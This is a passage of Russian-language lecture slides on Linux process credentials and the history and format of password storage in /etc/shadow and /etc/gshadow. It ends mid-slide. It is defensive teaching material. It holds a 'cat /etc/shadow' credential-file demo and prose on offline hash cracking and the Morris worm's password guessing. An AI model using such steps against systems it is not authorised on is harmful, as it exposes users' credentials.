<div class="text-xs opacity-70 mt-2">
Linux v6.18:
<a href="https://github.com/torvalds/linux/blob/v6.18/include/linux/cred.h#L352">cred.h#L352</a> ·
<a href="https://github.com/torvalds/linux/blob/v6.18/kernel/sys.c#L1033">sys.c#L1033</a>.
</div>

<Refs ids="linux-kernel" />

<!--
Макрос current_cred_xxx – «выбор поля из cred текущего процесса». from_kuid_munged
переводит внутренний kuid_t в число для пользовательского пространства с учётом
user namespace – поэтому в контейнере вы можете видеть другой UID, чем видит ядро.
-->

---

# Исходный код ядра: DAC-проверка по fsuid

<div class="grid grid-cols-[1.25fr_1fr] gap-4">
<div>

<CodeSnippet src="snippets/namei-acl_permission_check.c" title="fs/namei.c" tag="Linux v6.18">
  <TCallout :line="9" :col="43" :span="15" :n="1" />
  <TCallout :line="20" :col="21" :span="25" :n="2" />
</CodeSnippet>

<div class="text-xs opacity-70 mt-1">
Linux v6.18:
<a href="https://github.com/torvalds/linux/blob/v6.18/fs/namei.c#L381">fs/namei.c#L381</a>
(сравнение с fsuid – строка 411).
</div>

</div>
<div>

Классическая DAC-проверка прав доступа – `acl_permission_check()`;
она выполняется почти при каждом обращении к файлу.

<div class="text-xs mt-2">
<div><span class="co-ball">1</span> «владелец ли я?» – UID владельца файла сравнивается с <b>fsuid</b> процесса, а не с реальным UID</div>
<div class="mt-1"><span class="co-ball">2</span> членство в группе – по fsgid и вторичным группам процесса (<code>group_info</code>)</div>
</div>

<div class="mt-2">

fsuid следует за euid: каждое изменение euid выравнивает fsuid, а развести их может
только <Man p="setfsuid(2)" /> – исторически он нужен файловым серверам (NFS).
Отсюда правило раздела 2.4: **доступ к файлам определяет эффективный UID**.

</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
Полный алгоритм – порядок «владелец → группа → остальные», ACL,
привилегия <code>CAP_DAC_OVERRIDE</code> – в лекции о разграничении доступа.
</div>

</div>
</div>

<Refs ids="linux-kernel man-credentials" />

<!--
Замыкаем линию euid/fsuid: в разделе 2.4 мы говорили «эффективный UID используется при
проверке прав доступа» – вот место, где это буквально происходит. Строго говоря, ядро
сравнивает с fsuid, но fsuid принудительно следует за euid (credentials(7)), так что для
обычных процессов это одно и то же; комментарий к generic_permission() прямо объясняет
замысел: "We use 'fsuid' for this, letting us set arbitrary permissions for filesystem
access without changing the 'normal' uids which are used for other things" (fs/namei.c,
строки 450–452). Детали алгоритма (быстрый путь mask*0111, сдвиги mode >>= 6 / >>= 3,
ACL) здесь сознательно не разбираем – это материал лекции 4.
-->

---

# Исходный код ядра: наследование при `fork`

<div class="grid grid-cols-2 gap-4">
<div>

<CodeSnippet src="snippets/fork-copy_process.c" title="kernel/fork.c" tag="Linux v6.18">
  <TCallout :line="8" :col="18" :span="26" :n="1" />
</CodeSnippet>

<CodeSnippet src="snippets/cred-prepare_creds.c" title="kernel/cred.c">
  <TCallout :line="8" :col="9" :span="38" :n="4" />
</CodeSnippet>

<div class="text-xs mt-1">
<div><span class="co-ball">1</span> создание процесса (<code>copy_process</code>) наследует учётные данные вызовом <code>copy_creds</code></div>
<div class="mt-1"><span class="co-ball">4</span> наследование из <Man p="credentials(7)" /> – это один <code>memcpy</code>: <b>побайтовая копия</b> всех UID/GID, capabilities и групп</div>
</div>

<div class="text-xs opacity-70 mt-1">
Linux v6.18:
<a href="https://github.com/torvalds/linux/blob/v6.18/kernel/fork.c#L2046">fork.c#L2046</a> ·
<a href="https://github.com/torvalds/linux/blob/v6.18/kernel/cred.c#L290">cred.c#L290</a> ·
<a href="https://github.com/torvalds/linux/blob/v6.18/kernel/cred.c#L219">cred.c#L219</a>.
</div>

</div>
<div>

<CodeSnippet src="snippets/cred-copy_creds.c" title="kernel/cred.c">
  <TCallout :line="10" :col="17" :span="26" :n="2" />
  <TCallout :line="17" :col="15" :span="16" :n="3" />
  <TCallout :line="21" :col="9" :span="39" :n="5" />
</CodeSnippet>

<div class="text-xs mt-1">
<div><span class="co-ball">2</span> поток (<code>CLONE_THREAD</code>) копии не получает – он разделяет <code>cred</code> своего процесса</div>
<div class="mt-1"><span class="co-ball">3</span> для нового процесса готовится копия <code>cred</code> родителя (слева внизу)</div>
<div class="mt-1"><span class="co-ball">5</span> копия фиксируется в <code>task_struct</code> потомка</div>
</div>

</div>
</div>

<Refs ids="linux-kernel man-credentials" />

<!--
Вся «магия» наследования – memcpy в prepare_creds. Отсюда же видно отличие потока от
процесса: CLONE_THREAD не копирует cred вообще. Это код, который выполнился в демо 04
между строками «after seteuid(ruid)» и «child after fork».
-->

---

# Исходный код ядра: setuid-бит при `execve`

<div class="grid grid-cols-[1.3fr_1fr] gap-4">
<div>

<CodeSnippet src="snippets/exec-bprm_fill_uid.c" title="fs/exec.c" tag="Linux v6.18">
  <TCallout :line="6" :col="9" :span="18" :n="1" />
  <TCallout :line="15" :col="9" :span="32" :n="2" />
  <TCallout :line="23" :col="17" :span="44" :n="3" />
</CodeSnippet>

</div>
<div>

<CodeSnippet src="snippets/commoncap-fix-ids.c" title="commoncap.c · cap_bprm_creds_from_file()">
  <TCallout :line="1" :col="9" :span="35" :rows="2" :n="4" />
</CodeSnippet>

<div class="text-xs mt-2">
<div><span class="co-ball">1</span> <code>mode</code> объявлен в прологе функции – локальная копия режима файла</div>
<div class="mt-1"><span class="co-ball">2</span> …и заполняется из inode исполняемого файла (<code>i_mode</code>) – те самые биты режима, включая setuid/setgid</div>
<div class="mt-1"><span class="co-ball">3</span> единственное изменение при setuid-запуске: euid := владелец файла (<code>vfsuid</code> прочитан из того же inode)</div>
<div class="mt-1"><span class="co-ball">4</span> затем сохранённый UID и fsuid выравниваются по новому euid – итог алгоритма из раздела 2.4</div>
</div>

<div class="mt-2">

Здесь же видно, когда setuid-бит игнорируется: монтирование с `nosuid`
и режим `no_new_privs` (<Man p="prctl(2)" />).

</div>

</div>
</div>

<div class="text-xs opacity-70 mt-1">
Linux v6.18:
<a href="https://github.com/torvalds/linux/blob/v6.18/fs/exec.c#L1534">exec.c#L1534</a>
(вызывается из execve(2); присваивание euid – строка 1577) ·
<a href="https://github.com/torvalds/linux/blob/v6.18/security/commoncap.c#L953">commoncap.c#L953</a>.
</div>

<Refs ids="linux-kernel man-execve" />

<!--
Замыкаем картину демо 03: euid=0 у passwd появился в bprm_fill_uid, а suid=fsuid=euid –
в cap_bprm_creds_from_file. Отсюда же два практических способа «выключить» setuid:
смонтировать ФС с nosuid или установить процессу no_new_privs.
-->

---
layout: section
---

# 3. Парольная аутентификация

<SectionTOC prefix="3" :current="1" :items="[
  'Исторический экскурс',
  'Теневой файл паролей <code>/etc/shadow</code> и групп <code>/etc/gshadow</code>',
  'Хеширование пароля',
  'Парольная политика',
]" />

---

# Пароль появился вместе с разделением времени

<div class="grid grid-cols-[1.25fr_1fr] gap-5">
<div>

- Пока машина выполняла **одну задачу**, доступ к ней ограничивали физически:
  машинный зал, операторы, расписание.
- **CTSS** (Compatible Time-Sharing System; МТИ, руководитель – Ф. Корбато;
  первая демонстрация – ноябрь 1961 г.) – одна из первых влиятельных
  **многопользовательских** систем: за одним мейнфреймом IBM – десятки
  исследователей за отдельными терминалами.
- У каждого пользователя – **личные файлы** и **квота машинного времени**. Общие
  ресурсы потребовали разграничения, а разграничение – достоверного ответа на
  вопрос «кто вошёл?». Решение CTSS – **пароль**, запрашиваемый при входе.

</div>
<div>

<InfoCard icon="key" head="Почему именно пароль">

из трёх факторов аутентификации – знание, предмет, свойство (биометрия) –
только **знание** в 1960-е не требовало дополнительной аппаратуры на каждом
терминале; выбор по экономике, а не по стойкости.

</InfoCard>

<v-click>

<div class="mt-3 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Хранение:</b> пароли лежали <b>открытым текстом</b> в системном файле
<code>UACCNT.SECRET</code>; процедура входа просто сравнивала введённое с хранимым.
Защитой считались права доступа к файлу – укравшему файл ничего «вскрывать»
не требовалось: учётные данные уже готовы к употреблению.
</div>

</v-click>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
Достаточно ли прав доступа, чтобы защитить открытый файл паролей? Первые же годы
эксплуатации CTSS дали отрицательный ответ – <b>два задокументированных инцидента</b>
на следующем слайде.
</div>

</v-click>

<Refs ids="ctss-50th corbato morris-thompson" />

<!--
По юбилейному сборнику CTSS (Уолден, Ван Влек, 2011) и статье Морриса–Томпсона.
Контекст: системы разделения времени впервые сделали машину общей – появились личные
файлы и квоты машинного времени, то есть то, что нужно разграничивать; CTSS
(продемонстрирована в ноябре 1961 г., руководитель Корбато) – одна из первых
влиятельных многопользовательских ОС. Пароль выбран по экономике: знание не требует
аппаратуры на терминале. Хранение – открытым текстом в файле UACCNT.SECRET под
служебной учётной записью: вход сравнивал открытые значения, а значит, укравшему файл
не нужно ничего вычислять. Риторический вопрос в конце – мостик к инцидентам 1962 и
1966 гг.
-->

---

# CTSS: открытый файл паролей утёк дважды

<div class="grid grid-cols-2 gap-4 text-xs">
<div class="p-3 border border-slate-400/40 rounded">
<b>1962 · умышленная кража – через побочную службу</b>
<div class="mt-1">
Аспирант Аллан Шерр, исследовавший производительность CTSS, получал лишь
<b>~4 часа машинного времени в семестр</b> (квота учитывала процессорное время, а не время за терминалом). Сначала он, имея доступ к системному коду,
правил учёт потреблённого времени; когда доступ отобрали – воспользовался службой
<b>офлайн-печати</b>: заявка на перфокарте принимала имя учётной записи и файла, и Шерр
заказал распечатку файла паролей <code>UACCNT.SECRET</code>, забрав её из лотка
субботним утром. Механизм входа не пострадал – пароли «унесла» печать. Паролями он
делился с коллегами; признание прозвучало лишь десятилетия спустя, в юбилейном
сборнике CTSS.
</div>
</div>
<div class="p-3 border border-slate-400/40 rounded">
<b>1966 · случайное раскрытие – административная ошибка</b>
<div class="mt-1">
Один администратор редактировал файл паролей, второй – «сообщение дня». Редактор
создавал временный файл с <b>предсказуемым именем</b>; файлы поменялись местами –
и каждому входящему вместо приветствия печаталось содержимое файла паролей. Заметивший
это Билл Мэтьюз намеренно <b>остановил мейнфрейм</b>, оборвав раздачу; Том Ван Влек
затем не один час менял пароли – в том числе на второй установке CTSS, которой ошибка
не коснулась: пользователи <b>повторяли пароли</b> между системами.
</div>
</div>
</div>

<v-click>

<div class="mt-3 p-3 border-l-4 border-teal-500 bg-teal-500/10">
<b>Урок:</b> файл с открытыми паролями компрометируется <b>любым</b> путём, которым он
доступен, – печатью, копией, резервной лентой, временным файлом редактора; сам механизм
входа ни в одном инциденте «взламывать» не пришлось, а после утечки неизбежен массовый
сброс паролей. Историю 1966 г. Моррис и Томпсон привели в статье 1979 г. как довод
в пользу отказа от открытого хранения.
</div>

</v-click>

<Refs ids="ctss-50th morris-thompson corbato" />

<!--
Оба инцидента – по воспоминаниям участников в юбилейном сборнике CTSS (2011).
1962: Шерру для диссертационных моделей не хватало квоты (~4 часа процессорного
времени в семестр); после закрытия доступа к учёту времени он получил файл паролей
UACCNT.SECRET (служебная учётная запись M1416) через службу офлайн-печати –
перфокарточная заявка называла учётную запись и файл, проверка прав на печать
не распространялась. Паролями делился; один из получателей вошёл в учётную запись
Фано и оставлял насмешливые сообщения; признался Шерр лишь на юбилейной встрече.
1966: два администратора, редактор с предсказуемым именем временного файла, файл
паролей вместо «сообщения дня»; Билл Мэтьюз остановил машину, Ван Влек менял пароли,
включая вторую установку CTSS – из-за повторного использования паролей. Урок: открытый
файл утекает по побочным путям (печать, копия, лента, temp-файл) при целом механизме
входа; Моррис и Томпсон использовали историю 1966 г. в статье 1979 г.
-->

---

# Ранний Unix: хранить не пароль, а одностороннее преобразование

<div>

Первый Unix повторил схему CTSS – <b>защищённый файл с открытыми паролями</b> – и быстро
убедился, что одних прав доступа мало: привилегированное копирование, временные файлы
и архивные носители всё равно раскрывают содержимое. Ответ (начало 1970-х): хранить
не пароль, а результат <b>одностороннего преобразования</b> – и повторять вычисление
при каждом входе.

</div>

<BlockFlow class="mt-3" :blocks="[
  { head: 'Пароль', sub: 'используется как ключ шифрования' },
  { head: 'Шифрование константы', fill: 'dark', sub: 'код по мотивам шифровальной\nмашины Hagelin M-209' },
  { head: 'Verifier в файле', sub: 'при входе вычисление повторяется\nи результаты сравниваются' },
]" />

<div class="mt-3 text-xs">
Пароль здесь – не сообщение, а <b>ключ</b>, шифрующий известную константу: по результату
ключ не восстановить, оригинал пароля в системе отсутствует. Но у схемы два изъяна:
функция <b>быстрая</b>, и у неё <b>нет соли</b>.
</div>

<v-click>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Экономика несолёного хеша:</b> функция детерминирована, поэтому кандидат
(например, <code>secret123</code>) хешируется <b>один раз</b> – и сравнивается сразу
со всеми записями базы: если этот пароль выбрали 50 пользователей из 1 000, одно
вычисление раскрывает все 50. Словарь «пароль → хеш» можно предвычислить заранее
и переносить между системами с тем же алгоритмом. Соль устраняет именно этот «эффект
масштаба» (раздел 3.3) – хотя подбор <b>одного</b> слабого пароля не останавливают
ни соль, ни одностороннее преобразование.
</div>

</v-click>

<Refs ids="morris-thompson" />

<!--
По Моррису–Томпсону: Unix сначала хранил настоящие пароли в защищённом файле; практика
показала, что ограничение доступа не спасает от привилегированных копий, временных
файлов и архивов. Поэтому Unix перешёл к одностороннему представлению: ранняя схема
построена по мотивам шифровальной машины Hagelin M-209 времён Второй мировой – пароль
использовался как ключ шифрования фиксированной константы, результат хранился как
verifier. Свойство одностороннего преобразования достигнуто, соли нет: одинаковые
пароли дают одинаковые записи. Отсюда экономика атакующего: один кандидат – одно
вычисление против всей базы, предвычисленные словари переносимы. Подчеркнуть и
ограничение: соль защищает не от подбора одного слабого пароля, а от разделения
стоимости атаки между жертвами.
-->

---

# 1979: слабые пароли – и ответ Version 7: соль и медленный `crypt`

<div class="grid grid-cols-2 gap-4">
<div>

**Эксперименты Морриса и Томпсона** с подбором паролей к ранней схеме:

- оптимизированная реализация проверяла кандидата за **~1,25 мс** (PDP-11/70) –
  без соли этого хватало для словарного перебора против всей базы;
- из **3 289** собранных паролей **~86 %** – короткие либо словарные; словарная
  атака нашла около трети **за ~5 минут** машинного времени;
- на одной установке пароли «генерировались случайно» (8 символов: строчные буквы
  и цифры), но у генератора было **мало начальных состояний** – дружественный
  атакующий перечислил все его выходы **за ~1 минуту**.

</div>
<div>

**Ответ Version 7 Unix – `crypt`:**

- **25 итераций** модифицированного DES: проверка намеренно медленная, а серийные
  аппаратные DES-платы к изменённому алгоритму неприменимы;
- **соль 12 бит** (4 096 вариантов), хранится **открыто** рядом с verifier – соль
  не секрет;
- ограничения, заложенные навсегда: учитываются только **первые 8 символов**,
  стоимость вычисления **фиксирована**.

<div class="mt-2 p-2 border-l-4 border-red-500 bg-red-500/10 text-xs">
<b>Попутный урок:</b> кажущаяся сложность пароля ничего не стоит, если процедура его
<b>генерации</b> предсказуема.
</div>

</div>
</div>

<v-click>

<div class="mt-3 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>К 1979 г. – два слоя защиты:</b> медленная односторонняя функция + соль. Но хеши
и соли по-прежнему лежали в общедоступном <code>/etc/passwd</code> – третий слой
впереди.
</div>

</v-click>

<Refs ids="morris-thompson man-crypt" />

<!--
Левая колонка – экспериментальная часть статьи 1979 г.: оптимизированная реализация
старой схемы – около 1,25 мс на кандидата на PDP-11/70; выборка 3 289 паролей, ~86 %
в легко описываемых категориях (короткие строки, словарные слова), словарная атака
нашла примерно треть за ~5 минут; отдельный случай – «случайные» 8-символьные пароли
от генератора с малым числом начальных состояний: все выходы перечислены примерно
за минуту (подбор был дружественным, без ущерба). Цифры характеризуют выборку, а не
долю реально скомпрометированных учётных записей. Правая колонка – ответ V7: crypt
из 25 итераций модифицированного DES (несовместимость с серийными DES-платами –
намеренная), 12-битная соль хранится открыто, соль не секрет; ограничения – 8 значимых
символов и фиксированная стоимость – позже станут причиной замены алгоритма
(раздел 3.3). Вывод: два слоя из трёх готовы.
-->

---

# Общедоступные хеши: пакет shadow появился до червя Морриса

<div>

Хеши и соли лежали в `/etc/passwd`, который **читаем всеми** (раздел 2.2): любой
локальный пользователь мог скопировать базу и перебирать её **офлайн** – без
ограничений частоты попыток и следов в журналах.

</div>

<div class="grid grid-cols-2 gap-4 mt-2 text-xs">
<div>

<div class="p-3 border border-slate-400/40 rounded">
<b>1987 · Shadow Password Suite</b><br/>
Обнаружив, что пользователь скачал <code>/etc/passwd</code> её системы по UUCP,
Julianne F. Haugh реализовала для SCO Xenix хранение хешей в отдельном закрытом
файле (развивая механизмы AT&T Unix); позднее пакет shadow перенесён в Linux.
Смысл: соль не «сломалась» – система просто <b>сама выдавала</b> атакующему хеши,
с которых начинается перебор.
</div>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10">
<b>Историческое уточнение:</b> механизм shadow <b>существовал до</b> червя Морриса.
Червь не «породил» теневой файл – он сделал опасность читаемых хешей очевидной
и ускорил распространение механизма.
</div>

</div>
<div class="p-3 border border-slate-400/40 rounded">
<b>1988 · червь Морриса (2 ноября)</b>
<div class="mt-1 space-y-1">
<div>– <b>четыре пути</b> распространения: переполнение буфера <code>fingerd</code>,
отладочный режим sendmail, доверенные хосты rsh/rexec – и <b>подбор паролей</b>;</div>
<div>– ступени подбора: пустой пароль → вариации имени учётной записи → встроенный
словарь из <b>432 слов</b> → системный <code>/usr/dict/words</code>; своя ускоренная
реализация <code>crypt</code>;</div>
<div>– соль не остановила: она <b>открыта</b> – червь читал её из записи и пересчитывал
кандидатов; подобранные пароли открывали соседние машины;</div>
<div>– поражено ~6 000 из ~60 000 машин сети; последствия – создание CERT и первый
приговор по закону о компьютерном мошенничестве (1990).</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Итог эволюции:</b> к концу 1980-х сложилась трёхслойная защита – <b>медленная
односторонняя функция</b> + <b>соль</b> + <b>закрытый файл</b>; разделы 3.2 и 3.3
разбирают каждый слой в современном Ubuntu.
</div>

</v-click>

<Refs ids="shadow-maint shadow-howto morris-worm fbi-morris" />

<!--
Завершение исторической дуги. Хеши оставались в world-readable passwd, потому что файл
нужен всем программам для перевода UID в имена; локальный пользователь копирует базу
и перебирает офлайн. 1987: J. F. Haugh после инцидента с копированием passwd по UUCP
пишет Shadow Suite для SCO Xenix (на базе механизмов AT&T); позднее пакет приходит
в Linux – тот самый shadow-utils раздела 3.2. Важная историографическая поправка:
shadow существовал до червя Морриса, червь лишь сделал проблему наглядной и ускорил
внедрение. Червь (подробности в правой колонке – по анализу Спаффорда и данным ФБР):
четыре пути распространения, ступенчатый подбор паролей со своей быстрой реализацией
crypt; соль, будучи открытой, от целевого перебора не защищает – защищал бы закрытый
файл, но он не чинит fingerd, sendmail и доверенные хосты. Масштаб – порядка 6 000 из
60 000 машин (оценка ФБР, точные числа неизвестны). Финальный teal – три слоя защиты,
структура разделов 3.2–3.3.
-->

---
layout: section
---

# 3. Парольная аутентификация

<SectionTOC prefix="3" :current="2" :items="[
  'Исторический экскурс',
  'Теневой файл паролей <code>/etc/shadow</code> и групп <code>/etc/gshadow</code>',
  'Хеширование пароля',
  'Парольная политика',
]" />

---

# `/etc/shadow`: назначение и формат

<div>

**`/etc/shadow`** – **теневой файл паролей**, предназначен для хранения хешей паролей 
и параметров их устаревания (<Man p="shadow(5)" />). На месте пароля в `/etc/passwd` 
помещается признак `x` (раздел 2.2).

Формат: текстовый файл; **одна строка – одна учётная запись**; строка состоит из **9 полей**,
разделённых двоеточием `:`. Все даты и интервалы представлены **в днях**; даты отсчитываются
от 1 января 1970 г.

</div>

<FieldRecord class="mt-3" size="0.82rem" legendSize="0.72rem" :cols="3"
  :fields="['bob', { t: '$y$j9T$qqeJ…$vZvV…', hot: true }, '20774', '0', '99999', '7', '', '', '']"
  :legend="[
    'имя пользователя – ссылка на /etc/passwd',
    { t: 'хеш пароля или спец. значение', hot: true },
    'дата последней смены пароля (кол-во дней с 01.01.1970)',
    'мин. число дней между сменами пароля',
    'макс. срок действия пароля',
    'период предупреждения об истечении срока действия пароля',
    'период неактивности после истечения срока действия до блокировки пароля',
    'дата блокировки учётной записи (кол-во дней с 01.01.1970)',
    'зарезервировано',
  ]"
/>

<div class="grid grid-cols-2 gap-4 mt-3 items-start text-xs">
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10">
<b>Поле 2 – специальные значения</b> (<Man p="shadow(5)" />)
<div class="mt-1 space-y-1">
<div><code>*</code> или <code>!</code> – вход <b>по паролю</b> невозможен (т.к. результат <code>crypt</code> не может начинаться с этих символов)</div>
<div><code>!хеш</code> – пароль заблокирован, прежний хеш сохранён (см. раздел 3.4)</div>
<div class="text-red-600"><i>пусто</i> – пароль не требуется (см. раздел 3.4)</div>
</div>
</div>
<div class="p-3 border border-slate-400/40 rounded">
<b>Поля 3–8 – политика устаревания</b><br/>
Задаётся с помощью периодов смены, предупреждения, неактивности и срока учётной записи; управляется
командой <Man p="chage(1)" /> – см. раздел 3.4. <br/><br/>
Значение по умолчанию <code>99999</code> в поле 5 – пароль фактически бессрочный.
</div>
</div>

<Refs ids="man-shadow man-chage" />

<!--
Определение: /etc/shadow – теневой файл паролей, продолжение истории из раздела 2.2:
хеш и политика устаревания вынесены из общедоступного passwd. Формат зеркалит passwd:
одна строка – одна запись, девять полей через двоеточие. Поле 2 – хеш или специальное
значение: * и ! не могут быть результатом crypt, поэтому вход по паролю невозможен;
!хеш – обратимая блокировка; пустое поле – пароль не требуется (опасно – демо 06).
Поля 3–8 – политика устаревания в днях от эпохи; разбор и настройка – раздел 3.4.
-->

---

# Пример `/etc/shadow`

<div class="grid grid-cols-[1.5fr_1fr] gap-4 items-start">
<div>

<TerminalCapture src="captures/17-etc-shadow.txt" section="1" title="Ubuntu Server 26.04 · cat /etc/shadow" fontSize="0.42rem" highlight="35-37">
  <TCallout :line="2" :col="6" :span="1" :n="1" />
  <TCallout :line="20" :col="17" :span="2" :n="2" />
  <TCallout :line="33" :col="8" :span="3" :n="3" />
  <TCallout :line="35" :col="5" :span="73" :n="4" />
  <TCallout :line="36" :col="7" :span="1" :n="5" />
  <TCallout :line="37" :col="81" :span="15" :n="6" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем файл:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> <code>root</code>: <code>*</code> – пароль не задан, вход по паролю невозможен (только ключи SSH или <code>su</code>/<code>sudo</code>)</div>
<div><span class="co-ball">2</span> псевдопользователи пакетов: <code>!*</code> или <code>!</code> – вход по паролю невозможен</div>
<div><span class="co-ball">3</span> <code>ubuntu</code> – хеш SHA-512 (<code>$6$…</code>): пароль администратора задан при установке системы</div>
<div><span class="co-ball">4</span> <code>bob</code> – хеш yescrypt: <code>$y$…</code> (формат хеша описан в разделе 3.3)</div>
<div><span class="co-ball">5</span> <code>carol</code>: <code>!</code> – пароль не задан при создании записи</div>
<div><span class="co-ball">6</span> политика устаревания: смена в день 20774, менять можно сразу (0), срок действия 99999 дней, предупреждать о смене за 7 дней</div>
</div>
</div>
</div>

<Refs ids="man-shadow" />

<!--
Реальный файл с демонстрационного сервера Ubuntu Server 26.04. У системных записей
и root – *, у записи, созданной без пароля (carol), – !; псевдопользователи
пакетов получают !* или !. Содержательные строки – у людей с установленным паролем
(у ubuntu хеш сокращён многоточием; на нашем стенде это SHA-512 из файла автоустановки):
хеш yescrypt и поля политики (20774 – день последней смены от 01.01.1970, 0 – менять
можно сразу, 99999 – бессрочно, 7 – предупреждение). Разные написания «вход по паролю
невозможен» (*, !, !*) равнозначны для проверки: ни одно не является допустимым
результатом crypt.
-->

---

# `/etc/gshadow`: назначение и формат

<div>

**`/etc/gshadow`** – теневой файл **групп**, предназначен для хранения хеша пароля группы 
и списка её администраторов (<Man p="gshadow(5)" />). **Пароль группы** позволяет 
пользователю, **не состоящему** в группе, временно войти в неё с помощью 
команды <Man p="newgrp(1)" />, предъявив пароль.

Формат: **одна строка – одна группа**; строка состоит из **4 полей**, разделённых `:`.

</div>

<FieldRecord class="mt-2" size="1rem" legendSize="0.78rem" :cols="2"
  :fields="['project', { t: '!', hot: true }, '', 'bob,alice']"
  :legend="[
    'имя группы – ссылка на значения в `/etc/group`',
    { t: 'хеш пароля группы или спец. значение', hot: true },
    'администраторы группы (`gpasswd -A`)',
    'члены группы – дублирует 4-е поле `/etc/group`',
  ]"
/>

<div class="grid grid-cols-[1fr_1.15fr] gap-4 mt-2 items-start">
<div>

<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Поле 2 – пароль группы</b>
<div class="mt-1 space-y-1">
<div>– <i>хеш</i> – <code>newgrp</code> впустит в группу по паролю даже не-члена</div>
<div>– <code>!</code> или <i>пусто</i> – пароль не задан: группа доступна <b>только членам</b>; в Debian/Ubuntu по умолчанию <code>!</code></div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>На практике</b> пароли групп применяются редко: членство (раздел 2.3) надёжнее
общего секрета, который нельзя отозвать у одного пользователя. Пример <code>newgrp</code> – раздел 3.4.
</div>

</v-click>

</div>
<div>

<TerminalCapture src="captures/17-etc-shadow.txt" section="2" title="Ubuntu Server 26.04 · строки /etc/gshadow" fontSize="0.5rem">
  <TCallout :line="9" :col="9" :span="1" :n="1" />
  <TCallout :line="9" :col="12" :span="9" :n="2" />
  <TCallout :line="3" :col="6" :span="2" :n="3" />
</TerminalCapture>

<div class="text-xs opacity-70 mt-1">
<span class="co-ball">1</span> пароль не задан ·
<span class="co-ball">2</span> члены – как в <code>/etc/group</code> ·
<span class="co-ball">3</span> администраторов нет
</div>

</div>
</div>

<Refs ids="man-gshadow man-gpasswd" />

<!--
Определение: gshadow – аналог shadow для групп; из /etc/group сюда вынесен пароль
группы, добавлен список администраторов. Пароль группы проверяет newgrp при смене
первичной группы процесса: зная пароль, в группу может временно войти даже не-член.
Четыре поля: имя, пароль, администраторы (gpasswd -A – могут менять пароль и состав,
не будучи root), члены (дублирует /etc/group). ! или пусто – пароля нет, группа
доступна только членам; это умолчание Debian/Ubuntu. Callout 3: поле администраторов
обычно пусто. На практике пароли групп редки: общий секрет не отзывается персонально.
-->

---

# Права доступа к `/etc/shadow` и `/etc/gshadow`

<div class="grid grid-cols-[1.25fr_1fr] gap-4 items-start">
<div>

<TerminalCapture src="captures/17-etc-shadow.txt" section="3" title="Ubuntu Server 26.04 · сеанс пользователя bob" fontSize="0.5rem">
  <TCallout :line="5" :col="1" :span="24" :n="1" />
  <TCallout :line="7" :col="1" :span="35" :n="2" />
  <TCallout :line="11" :col="4" :span="1" :n="3" />
  <TCallout :line="9" :col="7" :span="1" :n="4" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем вывод:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> <code>0640 root:shadow</code> – читают только root и группа shadow; у <code>gshadow</code> – те же права</div>
<div><span class="co-ball">2</span> обычному пользователю файл недоступен даже на чтение</div>
<div><span class="co-ball">3</span> <code>passwd</code> и <code>gpasswd</code> – setuid root: процессы запускаются от root, поэтому запись хеша нового пароля доступна</div>
<div><span class="co-ball">4</span> <code>chage</code> – setgid shadow: чтение полей политики без прав root</div>
</div>
</div>
</div>

<div class="mt-3 p-3 border-l-4 border-teal-500 bg-teal-500/10">
<b>Принцип разделения:</b> открытые данные учётных записей (<code>/etc/passwd</code>,
<code>/etc/group</code> с правами <code>0644</code>) отделены от секретных
(<code>/etc/shadow</code>, <code>/etc/gshadow</code> с правами <code>0640</code>).
«Файл не должен быть доступен на чтение обычным пользователям» – <Man p="shadow(5)" />:
офлайн-перебор хешей требует сначала заполучить теневой файл паролей.
</div>

<div class="text-xs opacity-70 mt-2">
Свой пароль пользователь изменяет setuid-программой <Man p="passwd(1)" /> (механизм
setuid-бита разобран в разделе 2.4) – чей пароль требуется изменить, программа определяет по <code>ruid</code>.
</div>
<div class="text-xs opacity-70 mt-2">
setgid-программа <Man p="chage(1)" /> используется как для чтения, так и для изменения параметров устаревания пароля; 
бит <code>setgid</code> позволяет выполнять чтение непривилегированному пользователю, запись требует прав root.
</div>

<Refs ids="man-shadow man-passwd1 shadow-howto" />

<!--
Права с демонстрационного сервера: 0640 root:shadow на обоих теневых файлах –
читают root и группа shadow, пишет только root; cat от имени bob – Permission denied.
Запись опосредована доверенными setuid-программами: passwd и gpasswd (setuid root);
chage – setgid shadow, ему достаточно чтения. Это замыкает сюжет раздела 2.4: passwd
работает с euid 0, а по ruid знает, чей пароль менять. Вывод – принцип разделения
открытых данных и секрета: чтобы начать офлайн-перебор, атакующему теперь нужен
не любой доступ к системе, а права root или группы shadow.
-->

---
layout: section
---

# 3. Парольная аутентификация

<SectionTOC prefix="3" :current="3" :items="[
  'Исторический экскурс',
  'Теневой файл паролей <code>/etc/shadow</code> и групп <code>/etc/gshadow</code>',
  'Хеширование пароля',
  'Парольная политика',
]" />

---

# Хеширование: проверка пароля без его хранения в открытом виде

<div class="text-xs opacity-70 mb-1">Установка пароля – <Man p="passwd(1)" /></div>

<BlockFlow size="0.8em" :blocks="[
  { head: 'Пароль', sub: 'вводит пользователь' },
  { head: '+ соль', sub: 'случайная, своя для\nкаждого пароля' },
  { head: 'Односторонняя функция', fill: 'dark', sub: 'медленное хеширование –\ncrypt(5)' },
  { head: '/etc/shadow', fill: 'accent', sub: '$алгоритм$параметры\n$соль$хеш' },
]" />

<div class="text-xs opacity-70 mb-1 mt-2">Вход в систему – login, sshd</div>

<BlockFlow size="0.8em" :blocks="[
  { head: 'Введённый пароль', sub: 'кандидат' },
